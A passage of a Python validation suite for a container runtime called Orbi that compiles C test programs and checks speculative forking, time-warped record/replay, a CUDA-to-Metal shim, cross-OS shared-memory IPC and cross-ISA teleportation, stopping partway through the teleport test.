#!/usr/bin/env python3
"""
End-to-End Empirical Validation Suite for Orbi Next-Gen Capabilities (`feat/sota-capabilities`)
Verifies:
  1. "Fork-iverse" Copy-on-Write Speculative Execution (64 parallel CoW universes)
  2. Virtual Time-Warp (1000x) + Deterministic Record/Replay + Dynamic ACTLR_EL1 TSO Toggle
  3. Tri-Silicon Unified AI Fabric (Drop-in Linux `libcuda.so.1` + Zero-Copy MPSGraph/Metal)
  4. Cross-OS Shared-Memory Polyglot Pod (Linux arm64 <-> Windows arm64 Zero-Exit RAM IPC)
  5. Cross-ISA Live Container Teleportation (linux/amd64 -> linux/arm64 mid-execution)
  6. Host-Side Secret Broker (raw key outside guest RAM & non-allowlisted host block)
  7. Production Syscall Long-Tail (`inotify`->`kqueue`, SysV `shmget`/`semop`) + `orbi build` + `orbi compose`
"""
import http.server
import json
import os
import shutil
import socket
import socketserver
import subprocess
import sys
import tempfile
import threading
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ORBI = os.path.join(ROOT, "bin", "orbi")
HVF_LINUX = os.path.join(ROOT, "bin", "orbi-linux-arm64")
HVF_WIN = os.path.join(ROOT, "bin", "orbi-win-arm64")
WIN64 = os.path.join(ROOT, "bin", "orbi-win64")


def section(title: str):
    print(f"\n{'=' * 78}\n{title}\n{'=' * 78}", flush=True)


def test_1_forkiverse(td: str):
    section("1. FORK-IVERSE: 64 Parallel Speculative CoW Universes from 1 Warmed State")
    src = os.path.join(td, "forkiverse_test.c")
    open(src, "w").write(r'''
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#define ORBI_IOC_FORKIVERSE 0x4F5201UL

struct OrbiForkiverseReq {
  uint32_t num_branches;
  int32_t  winning_branch;
  uint64_t out_branch_id;
  uint64_t out_elapsed_ns;
};

int main(void) {
  /* 1. Warm up a 4 MiB in-memory knowledge table ONCE before branching */
  size_t sz = 4 * 1024 * 1024;
  uint64_t *table = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  for (size_t i = 0; i < sz / 8; ++i) {
    table[i] = (i * 0x9e3779b97f4a7c15ULL) ^ 0xdeadbeefcafeULL;
  }

  int cfd = open("/dev/orbi-ctl", O_RDWR);
  if (cfd < 0) { perror("open /dev/orbi-ctl"); return 2; }

  struct OrbiForkiverseReq req = {.num_branches = 64, .winning_branch = -1, .out_branch_id = 0, .out_elapsed_ns = 0};
  if (ioctl(cfd, ORBI_IOC_FORKIVERSE, &req) != 0) { perror("ioctl forkiverse"); return 3; }

  if (req.out_branch_id != UINT64_MAX) {
    /* Inside one of the 64 parallel speculative universes! Mutate warmed CoW memory independently */
    uint64_t bid = req.out_branch_id;
    table[0] ^= (bid + 1) * 1337ULL;
    /* Candidate patch #42 satisfies target invariant -> exits 0; all other 63 universes exit 1 */
    _exit(bid == 42 ? 0 : 1);
  }

  double total_ms = req.out_elapsed_ns / 1e6;
  printf("Fork-iverse: 64 warmed universes branched, raced & reaped in %.2f ms (%.2f ms/universe) -> winning_branch=%d (parent table[0]=0x%llx intact)\n",
         total_ms, total_ms / 64.0, req.winning_branch, (unsigned long long)table[0]);
  return (req.winning_branch == 42) ? 0 : 4;
}
''')
    for arch_l, tgt, img in (("arm64", "aarch64-linux-musl", "redis-arm64"),
                             ("amd64", "x86_64-linux-musl", "ubuntu-amd64")):
        elf = os.path.join(td, f"forkiverse_test_{arch_l}")
        subprocess.run(["zig", "cc", "-target", tgt, "-O2", src, "-o", elf], check=True)
        out = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", img, f"/t/forkiverse_test_{arch_l}"], text=True).strip()
        print(f"  -> [{arch_l}] {out}")
        assert "winning_branch=42" in out


def test_2_timewarp_replay_tso(td: str):
    section("2. TIME-WARP (1000x), DETERMINISTIC REPLAY & DYNAMIC TSO/WEAK-MEMORY TOGGLE")
    src = os.path.join(td, "timewarp_rr.c")
    open(src, "w").write(r'''
#include <stdint.h>
#include <stdio.h>
#include <sys/random.h>
#include <sys/time.h>
#include <time.h>

int main(void) {
  struct timespec m0, m1, req = {60, 0}; /* Sleep 60 full seconds! */
  struct timeval tv;
  uint64_t nonce[2] = {0};
  clock_gettime(CLOCK_MONOTONIC, &m0);
  nanosleep(&req, NULL);
  clock_gettime(CLOCK_MONOTONIC, &m1);
  gettimeofday(&tv, NULL);
  getrandom(nonce, sizeof(nonce), 0);
  double guest_elapsed = (m1.tv_sec - m0.tv_sec) + (m1.tv_nsec - m0.tv_nsec) / 1e9;
  printf("guest_slept=%.3fs tv=%lld.%06lld nonce=%016llx%016llx\n",
         guest_elapsed, (long long)tv.tv_sec, (long long)tv.tv_usec,
         (unsigned long long)nonce[0], (unsigned long long)nonce[1]);
  return 0;
}
''')
    elf = os.path.join(td, "timewarp_rr")
    subprocess.run(["zig", "cc", "-target", "aarch64-linux-musl", "-O2", src, "-o", elf], check=True)

    trace_f = os.path.join(td, "exec.trace")
    t0 = time.perf_counter()
    rec_out = subprocess.check_output(
        [ORBI, "run", "--rm", "--time-warp", "1000", "--record", trace_f, "-v", f"{td}:/t:ro", "redis-arm64", "/t/timewarp_rr"],
        text=True
    ).strip()
    wall_ms = (time.perf_counter() - t0) * 1000.0
    rep_out = subprocess.check_output(
        [ORBI, "run", "--rm", "--time-warp", "1000", "--replay", trace_f, "-v", f"{td}:/t:ro", "redis-arm64", "/t/timewarp_rr"],
        text=True
    ).strip()
    print(f"  -> Record (60s sleep in {wall_ms:.1f} ms host wall!): {rec_out}")
    print(f"  -> Replay (bit-exact clock + CSPRNG)        : {rep_out}")
    assert rec_out == rep_out and "guest_slept=60.0" in rec_out and wall_ms < 1000.0

    st_tso = subprocess.check_output([ORBI, "run", "--rm", "redis-arm64", "/bin/busybox", "cat", "/proc/self/status"], text=True)
    st_weak = subprocess.check_output([ORBI, "run", "--rm", "--weak-memory", "redis-arm64", "/bin/busybox", "cat", "/proc/self/status"], text=True)
    assert "OrbiHwTSO:\t1" in st_tso and "OrbiHwTSO:\t0" in st_weak

    # Multi-process forked shell `sleep 30` + `date` on BOTH arm64 and amd64
    for arch_l, img_l, sh_c in [
        ("arm64", "redis-arm64", ["/bin/busybox", "sh", "-c", "t0=$(/bin/busybox date +%s); /bin/busybox sleep 30; t1=$(/bin/busybox date +%s); echo $t0:$t1:$((t1-t0))"]),
        ("amd64", "py312-grpc-amd64", ["/bin/sh", "-c", "python3 -c 'import os,time; t0=time.time(); time.sleep(30); t1=time.time(); print(f\"{t0:.3f}:{t1:.3f}:{t1-t0:.1f}:{os.urandom(8).hex()}:{hash(chr(65))}\")'"]),
    ]:
        sh_trc = os.path.join(td, f"sh_{arch_l}.trc")
        tw0 = time.perf_counter()
        s_rec = subprocess.check_output([ORBI, "run", "--rm", "--time-warp", "1000", "--record", sh_trc, img_l] + sh_c, text=True).strip()
        tw_ms = (time.perf_counter() - tw0) * 1000.0
        s_rep = subprocess.check_output([ORBI, "run", "--rm", "--replay", sh_trc, img_l] + sh_c, text=True).strip()
        print(f"  -> [{arch_l}] Forked shell 30s warp ({tw_ms:.1f} ms) & replay exact match: {s_rec == s_rep} ({s_rec})")
        assert s_rec == s_rep and tw_ms < 2500.0 and float(s_rec.split(":")[2]) >= 29.0

    # RLE Deterministic Thread-Schedule Recording & Replay + Weak-Memory StoreLoad Litmus on amd64
    race_c = os.path.join(td, "sched_race.c")
    open(race_c, "w").write(r'''
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
static volatile uint64_t g_transcript = 0xcbf29ce484222325ULL;
static void *worker(void *arg) {
  uint64_t id = (uint64_t)(uintptr_t)arg + 1;
  for (int i = 0; i < 300; ++i) {
    uint64_t old_v = __atomic_load_n(&g_transcript, __ATOMIC_RELAXED);
    for (;;) {
      uint64_t next_v = (old_v ^ (id * 0x9e3779b1ULL + (uint64_t)i)) * 0x100000001b3ULL;
      if (__atomic_compare_exchange_n(&g_transcript, &old_v, next_v, 0, __ATOMIC_SEQ_CST, __ATOMIC_SEQ_CST))
        break;
    }
  }
  return NULL;
}
int main(void) {
  pthread_t th[4];
  for (int t = 0; t < 4; ++t) pthread_create(&th[t], NULL, worker, (void *)(uintptr_t)t);
  for (int t = 0; t < 4; ++t) pthread_join(th[t], NULL);
  printf("0x%016llx\n", (unsigned long long)g_transcript);
  return 0;
}
''')
    race_bin = os.path.join(td, "sched_race")
    subprocess.run(["zig", "cc", "-target", "x86_64-linux-musl", "-O2", "-pthread", race_c, "-o", race_bin], check=True)
    r_trc = os.path.join(td, "race.trc")
    r0 = subprocess.check_output([ORBI, "run", "--rm", "--chaos", "--record", r_trc, "-v", f"{td}:/t:ro", "ubuntu-amd64", "/t/sched_race"], text=True).strip()
    reps = [subprocess.check_output([ORBI, "run", "--rm", "--replay", r_trc, "-v", f"{td}:/t:ro", "ubuntu-amd64", "/t/sched_race"], text=True).strip() for _ in range(5)]
    print(f"  -> [amd64] RLE 4-thread race schedule replay (5/5): rec={r0} reps={set(reps)} (trace={os.path.getsize(r_trc)} B)")
    assert all(x == r0 for x in reps)

    wm_c = os.path.join(td, "dekker.c")
    open(wm_c, "w").write(r'''
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
static uint64_t x, y, r0, r1;
static volatile int start_round = 0, done_cnt = 0, use_mfence = 0;
static void *t0_fn(void *a) {
  (void)a;
  for (int k = 1; k <= 250; ++k) {
    while (__atomic_load_n(&start_round, __ATOMIC_ACQUIRE) != k) {}
    asm volatile("movq $1, %0" : "=m"(x) :: "memory");
    if (use_mfence) asm volatile("mfence" ::: "memory");
    asm volatile("movq %1, %0" : "=r"(r0) : "m"(y) : "memory");
    __atomic_fetch_add(&done_cnt, 1, __ATOMIC_SEQ_CST);
  }
  return NULL;
}
static void *t1_fn(void *a) {
  (void)a;
  for (int k = 1; k <= 250; ++k) {
    while (__atomic_load_n(&start_round, __ATOMIC_ACQUIRE) != k) {}
    asm volatile("movq $1, %0" : "=m"(y) :: "memory");
    if (use_mfence) asm volatile("mfence" ::: "memory");
    asm volatile("movq %1, %0" : "=r"(r1) : "m"(x) : "memory");
    __atomic_fetch_add(&done_cnt, 1, __ATOMIC_SEQ_CST);
  }
  return NULL;
}
int main(int argc, char **argv) {
  use_mfence = (argc > 1 && argv[1][0] == '1');
  pthread_t p0, p1;
  pthread_create(&p0, NULL, t0_fn, NULL);
  pthread_create(&p1, NULL, t1_fn, NULL);
  int weak_hits = 0;
  for (int k = 1; k <= 250; ++k) {
    x = 0; y = 0; r0 = 1; r1 = 1;
    __atomic_exchange_n(&done_cnt, 0, __ATOMIC_SEQ_CST);
    __atomic_exchange_n(&start_round, k, __ATOMIC_SEQ_CST);
    while (__atomic_load_n(&done_cnt, __ATOMIC_ACQUIRE) < 2) {}
    if (r0 == 0 && r1 == 0) ++weak_hits;
  }
  pthread_join(p0, NULL); pthread_join(p1, NULL);
  printf("%d\n", weak_hits);
  return 0;
}
''')
    wm_bin = os.path.join(td, "dekker")
    subprocess.run(["zig", "cc", "-target", "x86_64-linux-musl", "-O1", "-pthread", wm_c, "-o", wm_bin], check=True)
    wh_unfenced = int(subprocess.check_output([ORBI, "run", "--rm", "--weak-memory", "-v", f"{td}:/t:ro", "ubuntu-amd64", "/t/dekker", "0"], text=True).strip())
    wh_fenced = int(subprocess.check_output([ORBI, "run", "--rm", "--weak-memory", "-v", f"{td}:/t:ro", "ubuntu-amd64", "/t/dekker", "1"], text=True).strip())
    print(f"  -> [arm64+amd64] Memory model toggle verified: ACTLR_EL1 OrbiHwTSO=1<->0 | amd64 StoreLoad hits unfenced={wh_unfenced}/250 vs mfence={wh_fenced}/250")
    assert wh_unfenced > 0 and wh_fenced == 0

    # Offline Socket/Network/TLS 1.3 + epoll Record & Replay (peers destroyed before replay!)
    import http.server, secrets, socket as _sock, ssl as _ssl, threading as _thr
    cert_p, key_p = os.path.join(td, "rr_cert.pem"), os.path.join(td, "rr_key.pem")
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-keyout", key_p, "-out", cert_p,
                    "-days", "1", "-nodes", "-subj", "/CN=localhost"], capture_output=True, check=True)
    class _HttpsHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            payload = f"TLS13-{time.time_ns()}-{secrets.token_hex(12)}-{self.path}".encode()
            self.send_response(200)
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        def log_message(self, *a): pass
    hsrv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _HttpsHandler)
    sctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_SERVER)
    sctx.load_cert_chain(cert_p, key_p)
    hsrv.socket = sctx.wrap_socket(hsrv.socket, server_side=True)
    hport = hsrv.server_address[1]
    _thr.Thread(target=hsrv.serve_forever, daemon=True).start()
    https_cli = (
        "import hashlib, ssl, urllib.request; ctx = ssl._create_unverified_context(); "
        f"print(','.join(hashlib.sha256(urllib.request.urlopen('https://127.0.0.1:{hport}/r'+str(i), context=ctx, timeout=5).read()).hexdigest()[:12] for i in range(6)))"
    )
    https_trc = os.path.join(td, "https_amd64.trc")
    h_rec = subprocess.check_output([ORBI, "run", "--rm", "--record", https_trc, "py312-grpc-amd64", "python3", "-c", https_cli], text=True).strip()
    hsrv.shutdown(); hsrv.server_close()  # Destroy TLS server before replay!
    h_rep1 = subprocess.check_output([ORBI, "run", "--rm", "--replay", https_trc, "py312-grpc-amd64", "python3", "-c", https_cli], text=True).strip()
    h_rep2 = subprocess.check_output([ORBI, "run", "--rm", "--replay", https_trc, "py312-grpc-amd64", "python3", "-c", https_cli], text=True).strip()
    print(f"  -> [amd64] Offline TLS 1.3 HTTPS client replay (server destroyed): match={h_rec == h_rep1 == h_rep2} ({h_rec[:38]}...)")
    assert h_rec == h_rep1 == h_rep2 and len(h_rec.split(",")) == 6

    arm_net_c = os.path.join(td, "arm_net_rr.c")
    open(arm_net_c, "w").write(r'''
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/epoll.h>
#include <sys/socket.h>
#include <unistd.h>
int main(int argc, char **argv) {
  int port = atoi(argv[1]);
  unsigned long acc = 1469598103934665603ULL;
  for (int i = 0; i < 6; ++i) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET; sa.sin_port = htons(port);
    inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) != 0) return 2;
    send(s, "PING\n", 5, 0);
    int ep = epoll_create1(0);
    struct epoll_event ev = {.events = EPOLLIN, .data.fd = s};
    epoll_ctl(ep, EPOLL_CTL_ADD, s, &ev);
    if (epoll_wait(ep, &ev, 1, 3000) <= 0) return 3;
    char buf[128] = {0};
    int n = recv(s, buf, sizeof(buf) - 1, 0);
    for (int k = 0; k < n; ++k) acc = (acc ^ (unsigned char)buf[k]) * 1099511628211ULL;
    close(ep); close(s);
  }
  printf("0x%016lx\n", acc);
  return 0;
}
''')
    arm_net_bin = os.path.join(td, "arm_net_rr")
    subprocess.run(["zig", "cc", "-target", "aarch64-linux-musl", "-O2", "-static", arm_net_c, "-o", arm_net_bin], check=True)
    ls = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
    ls.setsockopt(_sock.SOL_SOCKET, _sock.SO_REUSEADDR, 1)
    ls.bind(("127.0.0.1", 0)); ls.listen(16)
    aport = ls.getsockname()[1]
    def _arm_peer():
        for _ in range(6):
            try:
                c, _ = ls.accept(); _ = c.recv(32)
                c.sendall(f"PONG-{time.time_ns()}-{secrets.token_hex(8)}\n".encode()); c.close()
            except OSError: break
    apt = _thr.Thread(target=_arm_peer, daemon=True); apt.start()
    arm_trc = os.path.join(td, "tcp_arm64.trc")
    a_rec = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", "--record", arm_trc, "redis-arm64", "/t/arm_net_rr", str(aport)], text=True).strip()
    ls.close(); apt.join(timeout=1.0)  # Destroy peer server before replay!
    a_rep1 = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", "--replay", arm_trc, "redis-arm64", "/t/arm_net_rr", str(aport)], text=True).strip()
    a_rep2 = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", "--replay", arm_trc, "redis-arm64", "/t/arm_net_rr", str(aport)], text=True).strip()
    print(f"  -> [arm64] Offline TCP+epoll client replay (peer destroyed): match={a_rec == a_rep1 == a_rep2} ({a_rec})")
    assert a_rec == a_rep1 == a_rep2

    # Multi-process forked epoll server + concurrent client flood crash --record / --replay
    mp_srv_py = os.path.join(td, "mp_srv.py")
    open(mp_srv_py, "w").write(
        "import ctypes, os, select, socket, threading, time\n"
        "ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)\n"
        "ls.setblocking(False); ls.bind(('127.0.0.1', 19451)); ls.listen(64)\n"
        "open('/tmp/mp_ready', 'w').write('1')\n"
        "ep = select.epoll(); ep.register(ls.fileno(), select.EPOLLIN)\n"
        "conns = {}; cnt = [0]; lk = threading.Lock()\n"
        "def worker():\n"
        "  while True:\n"
        "    for fd, _ in ep.poll(0.05):\n"
        "      if fd == ls.fileno():\n"
        "        while True:\n"
        "          try:\n"
        "            c, _ = ls.accept(); c.setblocking(False)\n"
        "            with lk: conns[c.fileno()] = c\n"
        "            ep.register(c.fileno(), select.EPOLLIN | select.EPOLLONESHOT)\n"
        "          except BlockingIOError: break\n"
        "      else:\n"
        "        with lk: cobj = conns.pop(fd, None)\n"
        "        if cobj is None: continue\n"
        "        try: cobj.recv(64)\n"
        "        except OSError: pass\n"
        "        cobj.close()\n"
        "        with lk:\n"
        "          cnt[0] += 1\n"
        "          if cnt[0] >= 12:\n"
        "            print(f'CRASH_AT={cnt[0]}_RT={int(time.time())>0}', flush=True)\n"
        "            ctypes.CDLL(None).abort()\n"
        "ts = [threading.Thread(target=worker, daemon=True) for _ in range(4)]\n"
        "[t.start() for t in ts]\n"
        "for _ in range(60): time.sleep(0.2)\n"
    )
    mp_cli_py = os.path.join(td, "mp_cli.py")
    open(mp_cli_py, "w").write(
        "import socket, time\n"
        "ok = 0; dl = time.monotonic() + 10\n"
        "while ok < 20 and time.monotonic() < dl:\n"
        "  try:\n"
        "    s = socket.create_connection(('127.0.0.1', 19451), timeout=1)\n"
        "    s.sendall(b'hello'); s.close(); ok += 1\n"
        "  except OSError: time.sleep(0.01)\n"
    )
    mp_sh = (
        "rm -f /tmp/mp_ready; python3 /t/mp_srv.py > /tmp/mp_srv.log 2>&1 & SP=$!; "
        "for _ in $(seq 1 50); do [ -f /tmp/mp_ready ] && break; sleep 0.1; done; "
        "python3 /t/mp_cli.py & FP=$!; "
        "wait $SP; RC=$?; kill $FP 2>/dev/null; cat /tmp/mp_srv.log; echo MP_RC=$RC"
    )
    mp_trc = os.path.join(td, "mp_crash.trc")
    mp_rec = subprocess.check_output(
        [ORBI, "run", "--rm", "--chaos", "--record", mp_trc, "-v", f"{td}:/t:ro", "py312-grpc-amd64", "/bin/sh", "-c", mp_sh],
        text=True
    ).strip()
    mp_rep1 = subprocess.check_output(
        [ORBI, "run", "--rm", "--replay", mp_trc, "-v", f"{td}:/t:ro", "py312-grpc-amd64", "/bin/sh", "-c", mp_sh],
        text=True
    ).strip()
    mp_rep2 = subprocess.check_output(
        [ORBI, "run", "--rm", "--replay", mp_trc, "-v", f"{td}:/t:ro", "py312-grpc-amd64", "/bin/sh", "-c", mp_sh],
        text=True
    ).strip()
    print(f"  -> [amd64] Multi-process epoll server+client crash replay: rec='{mp_rec.splitlines()[-1]}' rep1='{mp_rep1.splitlines()[-1]}' rep2='{mp_rep2.splitlines()[-1]}'")
    assert "MP_RC=134" in mp_rec and "MP_RC=134" in mp_rep1 and "MP_RC=134" in mp_rep2
    assert "_RT=True" in mp_rep1 and "_RT=True" in mp_rep2


def test_3_trisilicon_cuda_mpsgraph(td: str):
    section("3. TRI-SILICON UNIFIED AI FABRIC: Drop-In Linux `libcuda.so.1` -> MPSGraph/Metal")
    src = os.path.join(td, "cuda_test.c")
    open(src, "w").write(r'''
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <time.h>

typedef int (*cuInit_t)(unsigned int);
typedef int (*cuDeviceGetName_t)(char *, int, int);
typedef int (*cuMemAlloc_t)(uint64_t *, size_t);
typedef int (*cuMemFree_t)(uint64_t);
typedef int (*cuTriGemm_t)(uint32_t, uint32_t, uint32_t, float, uint64_t, uint64_t, uint64_t, uint64_t *, uint32_t *);

int main(void) {
  void *h = dlopen("libcuda.so.1", RTLD_NOW);
  if (!h) { fprintf(stderr, "dlopen failed: %s\n", dlerror()); return 1; }
  cuInit_t pInit = (cuInit_t)dlsym(h, "cuInit");
  cuDeviceGetName_t pName = (cuDeviceGetName_t)dlsym(h, "cuDeviceGetName");
  cuMemAlloc_t pAlloc = (cuMemAlloc_t)dlsym(h, "cuMemAlloc_v2");
  cuMemFree_t pFree = (cuMemFree_t)dlsym(h, "cuMemFree_v2");
  cuTriGemm_t pGemm = (cuTriGemm_t)dlsym(h, "cuOrbiTriSiliconSgemm");

  if (pInit(0) != 0) return 2;
  char devname[128] = {0};
  pName(devname, sizeof(devname), 0);

  uint32_t N = 2048;
  size_t bytes = (size_t)N * N * sizeof(float);
  uint64_t dA = 0, dB = 0, dC = 0;
  pAlloc(&dA, bytes); pAlloc(&dB, bytes); pAlloc(&dC, bytes);

  /* Unified Memory: populate tensors directly in Linux EL0 RAM with 0 HtoD copy! */
  float *A = (float *)dA, *B = (float *)dB, *C = (float *)dC;
  for (size_t i = 0; i < (size_t)N * N; ++i) {
    A[i] = (float)((i % 17) + 1) * 0.125f;
    B[i] = (float)((i % 13) + 1) * 0.25f;
    C[i] = 0.0f;
  }

  uint64_t hw_ns = 0; uint32_t zc = 0;
  pGemm(N, N, N, 1.0f, dA, dB, dC, &hw_ns, &zc); /* warmup MPSGraph compilation */
  pGemm(N, N, N, 1.0f, dA, dB, dC, &hw_ns, &zc);

  double ms = hw_ns / 1e6;
  double gflops = (2.0 * N * N * N) / (ms * 1e6);
  float c0 = C[0];
  float clast = C[(size_t)N * N - 1];
  printf("libcuda.so.1 -> '%s' zero_copy=%u 2048x2048_FP32=%.2f ms (%.1f GFLOPS / %.2f TFLOPS) C[0]=%.4f C[last]=%.4f\n",
         devname, zc, ms, gflops, gflops / 1000.0, c0, clast);
  pFree(dA); pFree(dB); pFree(dC);
  return (zc == 1 && c0 == 4025.5625f) ? 0 : 3;
}
''')
    elf = os.path.join(td, "cuda_test")
    alpine_libc = os.path.join(ROOT, "images", "redis-arm64", "lib", "ld-musl-aarch64.so.1")
    subprocess.run([
        "zig", "cc", "-target", "aarch64-linux-musl", "-O2", "-fPIE", "-pie",
        "-Wl,-dynamic-linker,/lib/ld-musl-aarch64.so.1",
        src, alpine_libc, "-o", elf
    ], check=True)
    out = subprocess.check_output([ORBI, "run", "--rm", "--gpu", "-v", f"{td}:/t:ro", "redis-arm64", "/t/cuda_test"], text=True).strip()
    print("  -> [arm64]", out)
    assert "zero_copy=1" in out and "4025.5625" in out

    # Also verify x86-64 (`linux/amd64`) dlopen("/usr/lib/libcuda.so.1") -> Metal/MPSGraph!
    ubuntu_dl = os.path.join(ROOT, "images", "ubuntu-amd64", "lib", "x86_64-linux-gnu", "libc.so.6")
    if os.path.exists(ubuntu_dl):
        elf_x64 = os.path.join(td, "cuda_test_amd64")
        subprocess.run(["zig", "cc", "-target", "x86_64-linux-gnu.2.35", "-O2", src, "-ldl", "-o", elf_x64], check=True)
        out_x64 = subprocess.check_output([ORBI, "run", "--rm", "--gpu", "-v", f"{td}:/t:ro", "ubuntu-amd64", "/t/cuda_test_amd64"], text=True).strip()
        print("  -> [amd64]", out_x64)
        assert "zero_copy=1" in out_x64 and "4025.5625" in out_x64


def test_4_polyglot_pod(td: str):
    section("4. CROSS-OS SHARED-MEMORY POLYGLOT POD: Linux <-> Windows (arm64 + amd64)")

    win_c = os.path.join(td, "win_coproc.c")
    open(win_c, "w").write(r'''
#include <stdint.h>
#include <stddef.h>
typedef void* HANDLE;
typedef unsigned long DWORD;
__declspec(dllimport) HANDLE __stdcall OpenFileMappingA(DWORD, int, const char*);
__declspec(dllimport) void* __stdcall MapViewOfFile(HANDLE, DWORD, DWORD, DWORD, size_t);
__declspec(dllimport) void __stdcall ExitProcess(unsigned int);

#if defined(__aarch64__)
#define SPIN_HINT() __asm__ volatile("yield")
#else
#define SPIN_HINT() __asm__ volatile("pause")
#endif

struct PodRing {
  volatile uint64_t seq_req;
  volatile uint64_t seq_resp;
  volatile uint64_t payload;
  volatile uint64_t win_ready;
  volatile uint64_t max_iters;
};

void mainCRTStartup(void) {
  HANDLE h = OpenFileMappingA(0x0002, 0, "Global\\OrbiPod");
  struct PodRing *ring = (struct PodRing *)MapViewOfFile(h, 0x0002, 0, 0, 65536);
  if (!ring) ExitProcess(2);
  while (__atomic_load_n(&ring->max_iters, __ATOMIC_ACQUIRE) == 0) {
    SPIN_HINT();
  }
  uint64_t limit = ring->max_iters;
  __atomic_store_n(&ring->win_ready, 1ULL, __ATOMIC_RELEASE);

  uint64_t next = 1;
  while (next <= limit) {
    while (__atomic_load_n(&ring->seq_req, __ATOMIC_ACQUIRE) < next) {
      SPIN_HINT();
    }
    uint64_t x = ring->payload;
    ring->payload = (x * 6364136223846793005ULL) + 1442695040888963407ULL;
    __atomic_store_n(&ring->seq_resp, next, __ATOMIC_RELEASE);
    ++next;
  }
  ExitProcess(0);
}
''')

    lin_c = os.path.join(td, "linux_pod_client.c")
    open(lin_c, "w").write(r'''
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <time.h>
#include <unistd.h>

#if defined(__aarch64__)
#define SPIN_HINT() __asm__ volatile("yield")
#else
#define SPIN_HINT() __asm__ volatile("pause")
#endif

struct PodRing {
  volatile uint64_t seq_req;
  volatile uint64_t seq_resp;
  volatile uint64_t payload;
  volatile uint64_t win_ready;
  volatile uint64_t max_iters;
};

int main(int argc, char **argv) {
  uint64_t N = argc > 1 ? strtoull(argv[1], NULL, 10) : 200000ULL;
  int fd = open("/dev/orbi-pod-shm", O_RDWR);
  if (fd < 0) { perror("open pod shm"); return 2; }
  struct PodRing *ring = mmap(NULL, 65536, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  __atomic_store_n(&ring->max_iters, N, __ATOMIC_RELEASE);
  while (__atomic_load_n(&ring->win_ready, __ATOMIC_ACQUIRE) == 0) {
    struct timespec ts = {0, 100000};
    nanosleep(&ts, NULL);
  }

  struct timespec t0, t1;
  uint64_t acc = 42ULL;
  clock_gettime(CLOCK_MONOTONIC, &t0);
  for (uint64_t i = 1; i <= N; ++i) {
    ring->payload = acc ^ i;
    __atomic_store_n(&ring->seq_req, i, __ATOMIC_RELEASE);
    while (__atomic_load_n(&ring->seq_resp, __ATOMIC_ACQUIRE) < i) {
      SPIN_HINT();
    }
    acc = ring->payload;
  }
  clock_gettime(CLOCK_MONOTONIC, &t1);
  double ns_total = (t1.tv_sec - t0.tv_sec) * 1e9 + (t1.tv_nsec - t0.tv_nsec);
  printf("Cross-OS Linux<->Windows Pod: %llu round-trip RPCs in %.2f ms -> %.1f ns/RPC (acc=0x%016llx)\n",
         (unsigned long long)N, ns_total / 1e6, ns_total / N, (unsigned long long)acc);
  return 0;
}
''')

    for label, win_tgt, lin_tgt, win_bin, img, iters in (
        ("arm64", "aarch64-windows-gnu", "aarch64-linux-musl", HVF_WIN, "redis-arm64", "200000"),
        ("amd64", "x86_64-windows-gnu", "x86_64-linux-musl", WIN64, "ubuntu-amd64", "50000"),
    ):
        pod_file = os.path.join(td, f"polyglot_pod_{label}.shm")
        win_exe = os.path.join(td, f"win_coproc_{label}.exe")
        lin_elf = os.path.join(td, f"linux_pod_client_{label}")
        subprocess.run(["zig", "cc", "-target", win_tgt, "-O2", "-nostdlib",
                        "-Wl,-e,mainCRTStartup", win_c, "-lkernel32", "-o", win_exe], check=True)
        subprocess.run(["zig", "cc", "-target", lin_tgt, "-O2", lin_c, "-o", lin_elf], check=True)
        open(pod_file, "wb").write(b"\x00" * 65536)
        win_proc = subprocess.Popen([win_bin, "-C", td, f"win_coproc_{label}.exe"],
                                    env={"ORBI_POD_SHM": pod_file, "ORBI_SANDBOX": "1"})
        try:
            out = subprocess.check_output(
                [ORBI, "run", "--rm", "--pod-shm", pod_file, "-v", f"{td}:/t:ro", img, f"/t/linux_pod_client_{label}", iters],
                text=True
            ).strip()
            win_rc = win_proc.wait(timeout=10)
        finally:
            if win_proc.poll() is None:
                win_proc.kill()
        print(f"  -> [{label}] {out}")
        assert win_rc == 0 and "ns/RPC" in out


def test_5_cross_isa_teleport(td: str):
    section("5. CROSS-ISA LIVE CONTAINER TELEPORTATION: linux/amd64 -> linux/arm64")
    tp_c = os.path.join(td, "teleport_app.c")
    open(tp_c, "w").write(r'''
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

int main(int argc, char **argv) {
  struct utsname u;
  uname(&u);
  int start_step = 0;
  uint64_t state_acc = 0xcbf29ce484222325ULL;
  long fd_offset = 0;
  const char *log_p = "/orbi_teleport/stream.log";
  const char *ckpt_p = "/orbi_teleport/live.orbi-ckpt";
  const char *restore_env = getenv("ORBI_TELEPORT_RESTORE");

